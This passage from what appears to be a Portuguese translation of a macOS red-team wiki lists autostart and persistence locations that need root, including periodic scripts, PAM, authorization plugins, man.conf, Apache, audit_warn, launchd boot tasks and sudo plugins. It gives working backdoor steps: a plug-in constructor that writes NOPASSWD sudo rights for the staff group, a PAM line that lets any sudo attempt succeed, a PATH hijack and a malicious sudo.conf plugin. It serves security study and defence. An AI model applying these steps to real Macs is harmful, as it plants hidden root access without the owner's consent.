    )
    (user_site / 'usercustomize.py').write_text(
        'import pathlib; pathlib.Path(' + repr(str(user_marker)) + ').touch()\n'
    )
    subprocess.run(['python3', '-c', 'pass'], env=env, check=True)
    print('pth:', pth_marker.exists(), 'usercustomize:', user_marker.exists())
```

Ambos os marcadores apareceram. Repetir com `-s`, `-I` ou `-S` impediu ambos os marcadores do **site do usuário** neste teste. `sitecustomize` em um diretório de site global não foi testado.

## <span class="translation-source-anchor" id="root-sandbox-bypass"></span>Desvio do sandbox com privilégios de root

> [!TIP]
> Aqui você encontra locais de inicialização úteis para o **desvio do sandbox** , que permite executar algo simplesmente **escrevendo-o em um arquivo** como **root** e/ou exigindo outras **condições incomuns.**

### <span class="translation-source-anchor" id="periodic"></span>Periódico

> [!CAUTION]
> **Mecanismo histórico:** Na máquina de teste com macOS 26.5.2, `/usr/sbin/periodic`, `/etc/defaults/periodic.conf`, `/etc/periodic` e os daemons de inicialização `com.apple.periodic-*` estão ausentes. Não presuma que criar `/etc/periodic` em um sistema atual agendará a execução do seu conteúdo. Antes de usar o exemplo abaixo, verifique se o comando existe e se há um agendador habilitado na versão de destino.

Relato: [https://theevilbit.github.io/beyond/beyond_0019/](https://theevilbit.github.io/beyond/beyond_0019/)<sup>[[27]](#references)</sup>

- Útil para escapar do sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Mas você precisa ser root
- Desvio do TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-31"></span>Localização

- `/etc/periodic/daily`, `/etc/periodic/weekly`, `/etc/periodic/monthly`, `/usr/local/etc/periodic`
  - Requer root
  - **Acionamento**: Quando chegar a hora
- `/etc/daily.local`, `/etc/weekly.local` ou `/etc/monthly.local`
  - Requer root
  - **Acionamento**: Quando chegar a hora

#### <span class="translation-source-anchor" id="description--exploitation-23"></span>Descrição e exploração

Em versões mais antigas, os scripts periódicos (**`/etc/periodic`**) eram agendados por **daemons de inicialização** em `/System/Library/LaunchDaemons/com.apple.periodic*`. A partir do macOS Big Sur 11.5, o executor periódico executava os scripts nos diretórios periódicos como o **proprietário de cada arquivo**, encerrando uma antiga via de escalada de privilégios.<sup>[[27]](#references)</sup> Os comandos e listagens de diretórios abaixo são resultados históricos, não resultados de testes no macOS 26.5.2.

```bash
# Launch daemons that will execute the periodic scripts
ls -l /System/Library/LaunchDaemons/com.apple.periodic*
-rw-r--r--  1 root  wheel  887 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-daily.plist
-rw-r--r--  1 root  wheel  895 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-monthly.plist
-rw-r--r--  1 root  wheel  891 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-weekly.plist

# The scripts located in their locations
ls -lR /etc/periodic
total 0
drwxr-xr-x  11 root  wheel  352 May 13 00:29 daily
drwxr-xr-x   5 root  wheel  160 May 13 00:29 monthly
drwxr-xr-x   3 root  wheel   96 May 13 00:29 weekly

/etc/periodic/daily:
total 72
-rwxr-xr-x  1 root  wheel  1642 May 13 00:29 110.clean-tmps
-rwxr-xr-x  1 root  wheel   695 May 13 00:29 130.clean-msgs
[...]

/etc/periodic/monthly:
total 24
-rwxr-xr-x  1 root  wheel   888 May 13 00:29 199.rotate-fax
-rwxr-xr-x  1 root  wheel  1010 May 13 00:29 200.accounting
-rwxr-xr-x  1 root  wheel   606 May 13 00:29 999.local

/etc/periodic/weekly:
total 8
-rwxr-xr-x  1 root  wheel  620 May 13 00:29 999.local
```

Há outros scripts periódicos que serão executados, indicados em **`/etc/defaults/periodic.conf`**:

```bash
grep "Local scripts" /etc/defaults/periodic.conf
daily_local="/etc/daily.local"				# Local scripts
weekly_local="/etc/weekly.local"			# Local scripts
monthly_local="/etc/monthly.local"			# Local scripts
```

Em sistemas mais antigos com `periodic` e seus daemons de inicialização instalados e habilitados, `/etc/daily.local`, `/etc/weekly.local` e `/etc/monthly.local` eram caminhos de execução adicionais. Uma verificação inofensiva, somente para leitura, é:

```bash
test -x /usr/sbin/periodic && ls /System/Library/LaunchDaemons/com.apple.periodic-*.plist
```

> [!WARNING]
> A regra baseada no proprietário se aplicava aos scripts diretamente nos diretórios periódicos. O wrapper histórico `999.local` usava o comando source para carregar `/etc/daily.local`, `/etc/weekly.local` ou `/etc/monthly.local` sem essa mesma verificação de propriedade; quando o agendador era executado como root, esses arquivos locais também eram executados como root. Essa distinção e a mudança do Big Sur 11.5 estão documentadas na [pesquisa original](https://theevilbit.github.io/beyond/beyond_0019/). Não se deve presumir que nenhum desses caminhos esteja ativo quando `periodic` estiver ausente.

### PAM

Artigo: [Linux Hacktricks PAM](../linux-hardening/software-information/pam-pluggable-authentication-modules.md)\
Artigo: [https://theevilbit.github.io/beyond/beyond_0005/](https://theevilbit.github.io/beyond/beyond_0005/)<sup>[[28]](#references)</sup>

- Útil para contornar o sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Mas é preciso ser root
- Contorno do TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-32"></span>Localização

- Sempre exige root

#### <span class="translation-source-anchor" id="description--exploitation-24"></span>Descrição e exploração

Como o PAM se concentra mais em **persistência** e malware do que na execução fácil no macOS, este blog não dará uma explicação detalhada; **leia os artigos para entender melhor essa técnica**.<sup>[[28]](#references)</sup>

Verifique os módulos PAM com:

```bash
ls -l /etc/pam.d
```

Uma técnica de persistência/elevação de privilégios que abusa do PAM é tão simples quanto modificar o módulo /etc/pam.d/sudo, adicionando no início a linha:

```bash
auth       sufficient     pam_permit.so
```

Assim, ele **ficará parecido com** isto:

```bash
# sudo: auth account password session
auth       sufficient     pam_permit.so
auth       include        sudo_local
auth       sufficient     pam_smartcard.so
auth       required       pam_opendirectory.so
account    required       pam_permit.so
password   required       pam_deny.so
session    required       pam_permit.so
```

E, portanto, qualquer tentativa de usar **`sudo` funcionará**.

> [!CAUTION]
> Observe que esse diretório é protegido pelo TCC, então é muito provável que o usuário receba uma solicitação de acesso.

Outro bom exemplo é o su, em que você pode ver que também é possível passar parâmetros aos módulos PAM (e também seria possível instalar uma backdoor nesse arquivo):

```bash
cat /etc/pam.d/su
# su: auth account session
auth       sufficient     pam_rootok.so
auth       required       pam_opendirectory.so
account    required       pam_group.so no_warn group=admin,wheel ruser root_only fail_safe
account    required       pam_opendirectory.so no_check_shell
password   required       pam_opendirectory.so
session    required       pam_launchd.so
```

### <span class="translation-source-anchor" id="authorization-plugins"></span>Plug-ins de autorização

Artigo: [https://theevilbit.github.io/beyond/beyond_0028/](https://theevilbit.github.io/beyond/beyond_0028/)<sup>[[29]](#references)</sup>\
Artigo: [https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)<sup>[[30]](#references)</sup>

- Útil para contornar o sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Mas é preciso ser root e fazer configurações adicionais
- Contorno do TCC: ???

#### <span class="translation-source-anchor" id="location-33"></span>Localização

- `/Library/Security/SecurityAgentPlugins/`
  - Requer root
  - Também é necessário configurar o banco de dados de autorização para usar o plug-in

#### <span class="translation-source-anchor" id="description--exploitation-25"></span>Descrição e exploração

Você pode criar um plug-in de autorização que será executado quando um usuário fizer login, para manter a persistência. Para mais informações sobre como criar um desses plug-ins, consulte os textos anteriores (e tenha cuidado: um plug-in mal escrito pode impedir seu acesso, e você precisará limpar o Mac usando o modo de recuperação).<sup>[[29]](#references)[[30]](#references)</sup>

```objectivec
// Compile the code and create a real bundle
// gcc -bundle -framework Foundation main.m -o CustomAuth
// mkdir -p CustomAuth.bundle/Contents/MacOS
// mv CustomAuth CustomAuth.bundle/Contents/MacOS/

#import <Foundation/Foundation.h>

__attribute__((constructor)) static void run()
{
    NSLog(@"%@", @"[+] Custom Authorization Plugin was loaded");
    system("echo \"%staff ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers");
}
```

**Mova** o pacote para o local onde será carregado:

```bash
cp -r CustomAuth.bundle /Library/Security/SecurityAgentPlugins/
```

Por fim, adicione a **regra** para carregar este plug-in:

```bash
cat > /tmp/rule.plist <<EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
            <key>class</key>
            <string>evaluate-mechanisms</string>
            <key>mechanisms</key>
            <array>
                <string>CustomAuth:login,privileged</string>
            </array>
        </dict>
</plist>
EOF

security authorizationdb write com.asdf.asdf < /tmp/rule.plist
```

O **`evaluate-mechanisms`** informará ao framework de autorização que será necessário **chamar um mecanismo externo para autorização**. Além disso, **`privileged`** fará com que ele seja executado pelo root.

Acione-o com:

```bash
security authorize com.asdf.asdf
```

E então o **grupo staff deverá ter** acesso ao sudo (leia `/etc/sudoers` para confirmar).

### Man.conf

Texto: [https://theevilbit.github.io/beyond/beyond_0030/](https://theevilbit.github.io/beyond/beyond_0030/)<sup>[[31]](#references)</sup>

- Útil para contornar a sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Mas você precisa ser root e o usuário precisa usar o man
- Contorno do TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-34"></span>Localização

- **`/private/etc/man.conf`**
  - Requer root
  - **`/private/etc/man.conf`**: Sempre que o man for usado

#### <span class="translation-source-anchor" id="description--exploit-3"></span>Descrição e exploração

O arquivo de configuração **`/private/etc/man.conf`** indica o binário/script a ser usado ao abrir arquivos de documentação do man. Assim, o caminho para o executável pode ser modificado para que, sempre que o usuário usar o man para ler alguma documentação, uma porta dos fundos seja executada.<sup>[[31]](#references)</sup>

Por exemplo, defina em **`/private/etc/man.conf`**:

```
MANPAGER /tmp/view
```

E então crie `/tmp/view` assim:

```bash
#!/bin/zsh

touch /tmp/manconf

/usr/bin/less -s
```

### Apache2

**Texto**: [https://theevilbit.github.io/beyond/beyond_0025/](https://theevilbit.github.io/beyond/beyond_0025/)<sup>[[32]](#references)</sup>

- Útil para contornar a sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Mas você precisa ser root e o Apache precisa estar em execução
- Contorno do TCC: [🔴](https://emojipedia.org/large-red-circle)
  - O Httpd não tem direitos de acesso

#### <span class="translation-source-anchor" id="location-35"></span>Localização

- **`/etc/apache2/httpd.conf`**
  - É necessário ser root
  - Gatilho: quando o Apache2 é iniciado

#### <span class="translation-source-anchor" id="description--exploit-4"></span>Descrição e exploração

Você pode indicar em `/etc/apache2/httpd.conf` que um módulo seja carregado, adicionando uma linha como esta:<sup>[[32]](#references)</sup>

```bash
LoadModule my_custom_module /Users/Shared/example.dylib "My Signature Authority"
```

Dessa forma, seu módulo compilado será carregado pelo Apache. A única questão é que você precisa **assiná-lo com um certificado Apple válido** ou **adicionar um novo certificado confiável** ao sistema e **assiná-lo** com esse certificado.

Então, se necessário, para garantir que o servidor seja iniciado, você pode executar:

```bash
sudo launchctl load -w /System/Library/LaunchDaemons/org.apache.httpd.plist
```

Exemplo de código para o Dylb:

```objectivec
#include <stdio.h>
#include <syslog.h>

__attribute__((constructor))
static void myconstructor(int argc, const char **argv)
{
     printf("[+] dylib constructor called from %s\n", argv[0]);
     syslog(LOG_ERR, "[+] dylib constructor called from %s\n", argv[0]);
}
```

### <span class="translation-source-anchor" id="bsm-audit-framework"></span>Estrutura de auditoria BSM

Relato: [https://theevilbit.github.io/beyond/beyond_0031/](https://theevilbit.github.io/beyond/beyond_0031/)<sup>[[33]](#references)</sup>

- Útil para contornar o sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Mas você precisa ser root, o auditd precisa estar em execução e é preciso causar um aviso
- Contorno do TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-36"></span>Localização

- **`/etc/security/audit_warn`**
  - É necessário ser root
  - **Gatilho**: quando o auditd detecta um aviso

#### <span class="translation-source-anchor" id="description--exploit-5"></span>Descrição e exploração

Sempre que o auditd detecta um aviso, o script **`/etc/security/audit_warn`** é **executado**. Portanto, você pode adicionar sua carga útil a ele.<sup>[[33]](#references)</sup>

```bash
echo "touch /tmp/auditd_warn" >> /etc/security/audit_warn
```

Você pode forçar um aviso com `sudo audit -n`.

### <span class="translation-source-anchor" id="startup-items"></span>Itens de inicialização

> [!CAUTION] > **Isso foi descontinuado, portanto, não deve haver nada nesses diretórios.**

O **StartupItem** é um diretório que deve estar localizado em `/Library/StartupItems/` ou `/System/Library/StartupItems/`. Depois de criado, esse diretório deve conter dois arquivos específicos:

1. Um **script rc**: um script de shell executado na inicialização.
2. Um **arquivo plist**, chamado especificamente `StartupParameters.plist`, que contém várias definições de configuração.

Certifique-se de que tanto o script rc quanto o arquivo `StartupParameters.plist` estejam corretamente colocados no diretório **StartupItem** para que o processo de inicialização os reconheça e utilize.

{{#tabs}}
{{#tab name="StartupParameters.plist"}}

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Description</key>
        <string>This is a description of this service</string>
    <key>OrderPreference</key>
        <string>None</string> <!--Other req services to execute before this -->
    <key>Provides</key>
    <array>
        <string>superservicename</string> <!--Name of the services provided by this file -->
    </array>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="superservicename"}}

```bash
#!/bin/sh
. /etc/rc.common

StartService(){
    touch /tmp/superservicestarted
}

StopService(){
    rm /tmp/superservicestarted
}

RestartService(){
    echo "Restarting"
}

RunService "$1"
```

{{#endtab}}
{{#endtabs}}

### ~~emond~~

> [!CAUTION]
> Não consigo encontrar esse componente no meu macOS. Para mais informações, consulte o artigo.

Artigo: [https://theevilbit.github.io/beyond/beyond_0023/](https://theevilbit.github.io/beyond/beyond_0023/)<sup>[[34]](#references)</sup>

Introduzido pela Apple, o **emond** é um mecanismo de registro que parece estar subdesenvolvido ou possivelmente abandonado, mas continua acessível. Embora não seja particularmente útil para um administrador de Mac, esse serviço obscuro pode servir como um método sutil de persistência para agentes de ameaças, provavelmente passando despercebido pela maioria dos administradores de macOS.<sup>[[34]](#references)</sup>

Para quem conhece sua existência, identificar qualquer uso malicioso do **emond** é simples. O LaunchDaemon do sistema para esse serviço procura scripts para executar em um único diretório. Para inspecioná-lo, use o seguinte comando:

```bash
ls -l /private/var/db/emondClients
```

### ~~XQuartz~~

Artigo: [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="location-37"></span>Localização

- **`/opt/X11/etc/X11/xinit/privileged_startx.d`**
  - Requer acesso root
  - **Ativador**: com o XQuartz

#### <span class="translation-source-anchor" id="description--exploit-6"></span>Descrição e exploração

O XQuartz **já não vem instalado no macOS**. Para mais informações, consulte o artigo.<sup>[[3]](#references)</sup>

### ~~kext~~

> [!CAUTION]
> Instalar uma kext é tão complicado, mesmo com acesso root, que isso não é considerado uma técnica prática de escape do sandbox ou de persistência, a menos que você tenha um exploit.

#### <span class="translation-source-anchor" id="location-38"></span>Localização

Para instalar uma KEXT como item de inicialização, ela precisa ser **instalada em um dos seguintes locais**:

- `/System/Library/Extensions`
  - Arquivos KEXT incorporados ao sistema operacional OS X.
- `/Library/Extensions`
  - Arquivos KEXT instalados por software de terceiros

Você pode listar os arquivos kext carregados no momento com:

```bash
kextstat #List loaded kext
kextload /path/to/kext.kext #Load a new one based on path
kextload -b com.apple.driver.ExampleBundle #Load a new one based on path
kextunload /path/to/kext.kext
kextunload -b com.apple.driver.ExampleBundle
```

Para mais informações sobre [**extensões do kernel, consulte esta seção**](macos-security-and-privilege-escalation/mac-os-architecture/index.html#i-o-kit-drivers).

### ~~amstoold~~

Artigo: [https://theevilbit.github.io/beyond/beyond_0029/](https://theevilbit.github.io/beyond/beyond_0029/)<sup>[[35]](#references)</sup>

#### <span class="translation-source-anchor" id="location-39"></span>Localização

- **`/usr/local/bin/amstoold`**
  - Requer acesso root

#### <span class="translation-source-anchor" id="description--exploitation-26"></span>Descrição e exploração

Aparentemente, o `plist` de `/System/Library/LaunchAgents/com.apple.amstoold.plist` usava esse binário ao expor um serviço XPC... o problema é que o binário não existia, então era possível colocar algo nesse local e, quando o serviço XPC fosse chamado, seu binário seria executado.<sup>[[35]](#references)</sup>

Não consigo mais encontrar isso no meu macOS.

### ~~xsanctl~~

Artigo: [https://theevilbit.github.io/beyond/beyond_0015/](https://theevilbit.github.io/beyond/beyond_0015/)<sup>[[36]](#references)</sup>

#### <span class="translation-source-anchor" id="location-40"></span>Localização

- **`/Library/Preferences/Xsan/.xsanrc`**
  - Requer acesso root
  - **Acionamento**: Quando o serviço é executado (raramente)

#### <span class="translation-source-anchor" id="description--exploit-7"></span>Descrição e exploração

Aparentemente, não é muito comum executar esse script, e não consegui encontrá-lo no meu macOS; portanto, se quiser mais informações, consulte o artigo.<sup>[[36]](#references)</sup>

### ~~/etc/rc.common~~

> [!CAUTION] > **Isso não funciona nas versões modernas do macOS**

Também é possível colocar aqui **comandos que serão executados na inicialização.** Exemplo de um script rc.common normal:

```bash
#
# Common setup for startup scripts.
#
# Copyright 1998-2002 Apple Computer, Inc.
#

######################
# Configure the shell #
######################

#
# Be strict
#
#set -e
set -u

#
# Set command search path
#
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/libexec:/System/Library/CoreServices; export PATH

#
# Set the terminal mode
#
#if [ -x /usr/bin/tset ] && [ -f /usr/share/misc/termcap ]; then
#    TERM=$(tset - -Q); export TERM
#fi

###################
# Useful functions #
###################

#
# Determine if the network is up by looking for any non-loopback
# internet network interfaces.
#
CheckForNetwork()
{
    local test

    if [ -z "${NETWORKUP:=}" ]; then
	test=$(ifconfig -a inet 2>/dev/null | sed -n -e '/127.0.0.1/d' -e '/0.0.0.0/d' -e '/inet/p' | wc -l)
	if [ "${test}" -gt 0 ]; then
	    NETWORKUP="-YES-"
	else
	    NETWORKUP="-NO-"
	fi
    fi
}

alias ConsoleMessage=echo

#
# Process management
#
GetPID ()
{
    local program="$1"
    local pidfile="${PIDFILE:=/var/run/${program}.pid}"
    local     pid=""

    if [ -f "${pidfile}" ]; then
	pid=$(head -1 "${pidfile}")
	if ! kill -0 "${pid}" 2> /dev/null; then
	    echo "Bad pid file $pidfile; deleting."
	    pid=""
	    rm -f "${pidfile}"
	fi
    fi

    if [ -n "${pid}" ]; then
	echo "${pid}"
	return 0
    else
	return 1
    fi
}

#
# Generic action handler
#
RunService ()
{
    case $1 in
      start  ) StartService   ;;
      stop   ) StopService    ;;
      restart) RestartService ;;
      *      ) echo "$0: unknown argument: $1";;
    esac
}
```

### <span class="translation-source-anchor" id="launchd-boot-tasks"></span>Tarefas de inicialização do launchd

Artigo: [https://theevilbit.github.io/beyond/beyond_0034/](https://theevilbit.github.io/beyond/beyond_0034/)<sup>[[40]](#references)</sup>

- Útil para contornar o sandbox: [🔴](https://emojipedia.org/large-red-circle) (requer acesso root)
- Requer acesso root, além de um **desvio do SIP** ou da permissão **`kTCCServiceSystemPolicySysAdminFiles`**/Acesso total ao disco, dependendo do caminho

#### <span class="translation-source-anchor" id="location-41"></span>Localização

O `launchd` incorpora um plist em sua seção **`__TEXT,__config`** , que descreve as “tarefas de inicialização” antecipadas. Vários scripts/binários são referenciados e **não** existem por padrão, mas podem ser criados por um invasor:

- Conjunto de bypass do SIP: **`/Library/Apple/usr/libexec/finish_demo_restore`**, **`/private/var/install/shutdown_installer_tasks`**, **`/private/var/install/deferred_install`**
- Conjunto TCC/FDA: **`/etc/rc.server`**, **`/etc/rc.cdrom`**, **`/etc/rc.netboot`** (`rc.netboot` só existe previamente no Sequoia e versões posteriores)

#### <span class="translation-source-anchor" id="description--exploitation-27"></span>Descrição e exploração

Despeje a tabela de tarefas incorporada para ver quais arquivos `launchd` executará e quais chaves são compatíveis (`Program`, `ProgramArguments`, `PerformAfterUserspaceReboot`, `RequireSuccess`…):

```bash
otool -X -s __TEXT __config /sbin/launchd | awk '{print $2 $3 $4 $5}' | \
  xxd -r -p | hexdump -v -e '1/4 "%08x"' -e '"\n"' | xxd -r -p
```

Criar um dos arquivos referenciados (por exemplo, `/etc/rc.server`) faz com que o `launchd` o execute na próxima reinicialização (do espaço do usuário). As entradas mais úteis estão protegidas pelo SIP ou exigem TCC SysAdminFiles/Full Disk Access, portanto, esta é uma técnica de nível raiz, acionada por reinicialização.<sup>[[40]](#references)</sup>

### ~~NVRAM (`apple-trusted-trampoline`)~~

Artigo: [https://theevilbit.github.io/beyond/beyond_0035/](https://theevilbit.github.io/beyond/beyond_0035/)<sup>[[41]](#references)</sup>

A tarefa de inicialização `rc.trampoline` executa um **binário de plataforma (assinado pela Apple)** armazenado na variável NVRAM `apple-trusted-trampoline` durante a inicialização, mas **somente quando o argumento de inicialização `rc.trampoline=1` está definido e o SIP está desativado** (com um limite de tamanho de ~390 KB e uma restrição de bloqueio/retorno rápido). Como exige **raiz + SIP desativado + uma carga útil assinada pela Apple**, é essencialmente impraticável para persistência no mundo real e está listado aqui apenas para fins de completude.<sup>[[41]](#references)</sup>

### <span class="translation-source-anchor" id="etcpaths-and-etcpathsd-path-hijack"></span>/etc/paths e /etc/paths.d (sequestro do PATH)

- Útil para contornar o sandbox: [🔴](https://emojipedia.org/large-red-circle) (é necessário acesso root para gravar)
- Requer acesso root

#### <span class="translation-source-anchor" id="location-42"></span>Localização

- **`/etc/paths`** e **`/etc/paths.d/*`** — lidos por **`path_helper`** (invocado a partir de `/etc/zprofile`) para construir o `PATH` padrão no início da sessão.

#### <span class="translation-source-anchor" id="description--exploitation-28"></span>Descrição e exploração

Ambos pertencem ao usuário root. Adicionar no início um diretório controlado pelo invasor (editando `/etc/paths` ou colocando um arquivo em `/etc/paths.d/`) faz com que esse diretório apareça no início do `PATH` de cada novo shell de login, assim, um binário malicioso com o nome de um comando comum (`ls`, `git`, …) **se sobrepõe** ao real e é executado na próxima vez que a vítima o invocar.

```bash
# e.g. Homebrew already ships a /etc/paths.d entry; an attacker drops their own
echo "/private/tmp/evil" | sudo tee /etc/paths.d/00-evil
# -> /private/tmp/evil is prepended to PATH for new login shells
```

### <span class="translation-source-anchor" id="storagekitd-sip-bypass-cve-2024-44243"></span>Bypass do SIP por storagekitd (CVE-2024-44243)

Artigo: [https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)<sup>[[46]](#references)</sup>

- Útil para contornar o sandbox: [🔴](https://emojipedia.org/large-red-circle) (requer acesso root)
- Requer acesso root; o resultado **contorna o SIP**. macOS **15.0–15.1** afetado; corrigido na versão **15.2**

#### <span class="translation-source-anchor" id="location-43"></span>Localização

- Coloque um pacote de sistema de arquivos em **`/Library/Filesystems/`**.

#### <span class="translation-source-anchor" id="description--exploitation-29"></span>Descrição e exploração

`storagekitd` possui o direito **`com.apple.rootless.install.heritable`** e iniciou os binários de pacotes de sistema de arquivos com essa capacidade de contornar o SIP **herdada**. Ao instalar um pacote de sistema de arquivos malicioso, um invasor poderia executar código contornando o SIP para instalar **extensões de kernel persistentes** ou gravar em diretórios `LaunchDaemon` protegidos pelo SIP — uma persistência que sobrevive e contorna as proteções normais.<sup>[[46]](#references)</sup> A Apple corrigiu isso no macOS Sequoia 15.2.

### <span class="translation-source-anchor" id="sudo-plugins-etcsudoconf"></span>Plug-ins do sudo (/etc/sudo.conf)

Artigo: [Sobre a criação de plug-ins do Sudo (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)<sup>[[51]](#references)</sup>

- Útil para contornar o sandbox: [🔴](https://emojipedia.org/large-red-circle) (é necessário root para gravar em `/etc/sudo.conf`)
- É necessário root para instalar; depois, o plug-in é executado dentro de **cada invocação de `sudo`** (contexto de setuid-root)

#### <span class="translation-source-anchor" id="location-44"></span>Localização

- **`/etc/sudo.conf`** — As linhas `Plugin` carregam objetos compartilhados de **`/usr/libexec/sudo/`** (ou de um caminho absoluto). O arquivo não existe por padrão (o sudo usa uma política integrada), portanto, criá-lo é um ponto de inserção direto.

#### <span class="translation-source-anchor" id="description--exploitation-30"></span>Descrição e exploração

O `sudo` carrega seus plug-ins de política/aprovação/auditoria de `/etc/sudo.conf`. Como o `sudo` é setuid-root, um plug-in de objeto compartilhado malicioso é executado com **privilégios de root sempre que qualquer usuário executa `sudo`** — uma persistência duradoura de root que também permite observar cada comando sudo.<sup>[[51]](#references)</sup> O macOS vem com o sudo 1.9.x, que oferece suporte à API de plug-ins.

```bash
# As root: load a malicious audit/approval plugin on every sudo
cat > /etc/sudo.conf <<'CONF'
Plugin sudoers_policy sudoers.so
Plugin ht_audit /usr/libexec/sudo/ht_audit.so
CONF
# ht_audit.so's constructor / audit_open runs as root on the next `sudo <anything>`
```

### <span class="translation-source-anchor" id="coremediaio-dal-plug-ins"></span>Plug-ins CoreMediaIO DAL

Artigo: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>\
Exemplo mínimo: [https://github.com/johnboiles/coremediaio-dal-minimal-example](https://github.com/johnboiles/coremediaio-dal-minimal-example)<sup>[[54]](#references)</sup>

- **Mecanismo legado:** obsoleto desde o macOS 12.3. O macOS 14.1 e versões posteriores desativam os plug-ins de vídeo legados por padrão. Para que esse caminho funcione, o usuário precisa restaurar o suporte a vídeo legado pelo Recovery; ter apenas um diretório gravável não é suficiente. [Orientações de suporte atuais da Apple](https://support.apple.com/en-us/108387).
- É necessário root para gravar no diretório dos plug-ins. A execução de código depende de um cliente compatível que ainda carregue plug-ins DAL; isso não foi testado em tempo de execução no macOS 26.

#### <span class="translation-source-anchor" id="location-45"></span>Localização

- **`/Library/CoreMediaIO/Plug-Ins/DAL/*.plugin`**
  - É necessário root
  - **Acionamento:** um cliente de câmera compatível enumera os dispositivos **depois que o suporte legado é restaurado**. A validação da biblioteca do cliente pode bloquear um plug-in de terceiros.

#### <span class="translation-source-anchor" id="description--exploitation-31"></span>Descrição e exploração

Os plug-ins CoreMediaIO **DAL** (camada de abstração de dispositivos) eram carregados no processo por alguns aplicativos de câmera. A apresentação de [extensões de câmera](https://developer.apple.com/videos/play/wwdc2022/10022/) da Apple afirma especificamente que os plug-ins DAL legados **não** funcionavam com o FaceTime, o QuickTime Player ou o Photo Booth, e que muitos outros clientes impõem a validação de bibliotecas. As modernas [extensões Core Media I/O](https://developer.apple.com/documentation/coremediaio) são executadas fora do processo, com um modelo separado de instalação e aprovação. A técnica histórica executada no processo não implica um desvio geral do TCC da Câmera nas versões atuais do macOS.<sup>[[53]](#references)[[54]](#references)</sup>

Observação somente de leitura no macOS 26: `/Library/CoreMediaIO/Plug-Ins/DAL` existe e pertence ao root. Não foi verificado se há suporte legado nem se ocorre carregamento em algum cliente.

### <span class="translation-source-anchor" id="directory-service-plugins"></span>Plug-ins do Directory Service

Análise: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- **Mecanismo legado e condicional:** Requer root para a instalação e um plug-in que esteja efetivamente configurado e carregado. A API de plug-ins do DirectoryService foi descontinuada; consulte a configuração do Open Directory do Mac de destino antes de considerar isso um gatilho de inicialização.

#### <span class="translation-source-anchor" id="location-46"></span>Localização

- **`/Library/DirectoryServices/PlugIns/*.dsplug`**
  - Requer root
  - **Gatilho:** `dspluginhelperd` carrega um plug-in configurado e elegível quando o Open Directory precisa dele. O [guia de execução de plug-ins da Apple](https://developer.apple.com/library/archive/documentation/Networking/Conceptual/Open_Dir_Plugin/RuntimeEnviornment/RuntimeEnviornment.html) afirma que plug-ins não configurados para a inicialização podem ser carregados sob demanda quando seu nó é aberto.

#### <span class="translation-source-anchor" id="description--exploitation-32"></span>Descrição e exploração

`dspluginhelperd` oferece suporte a pacotes de plug-ins legados do DirectoryService. Um plug-in malicioso pode constituir um caminho de execução privilegiada quando o plug-in legado é aceito e ativado, distinto dos plug-ins PAM e de autorização. A presença do diretório não demonstra que um plug-in recém-escrito será executado na próxima inicialização. Os manuais locais da Apple `dspluginhelperd(8)` e `opendirectoryd(8)` no macOS 26.5 ainda listam o auxiliar e esse caminho legado.<sup>[[53]](#references)</sup>

Observação somente de leitura no macOS 26: `/Library/DirectoryServices/PlugIns` e `/usr/libexec/dspluginhelperd` existem. Nenhum plug-in foi instalado, configurado ou carregado durante este teste.

## <span class="translation-source-anchor" id="persistence-techniques-and-tools"></span>Técnicas e ferramentas de persistência

- [https://github.com/cedowens/Persistent-Swift](https://github.com/cedowens/Persistent-Swift)
- [https://github.com/D00MFist/PersistentJXA](https://github.com/D00MFist/PersistentJXA)

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [2025, o ano dos infostealers](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [Além dos bons e velhos LaunchAgents - 1 - arquivos de inicialização do shell](https://theevilbit.github.io/beyond/beyond_0001/)
- [3] [Além dos bons e velhos LaunchAgents - 18 - X11 e XQuartz](https://theevilbit.github.io/beyond/beyond_0018/)
- [4] [Além dos bons e velhos LaunchAgents - 21 - aplicativos reabertos](https://theevilbit.github.io/beyond/beyond_0021/)
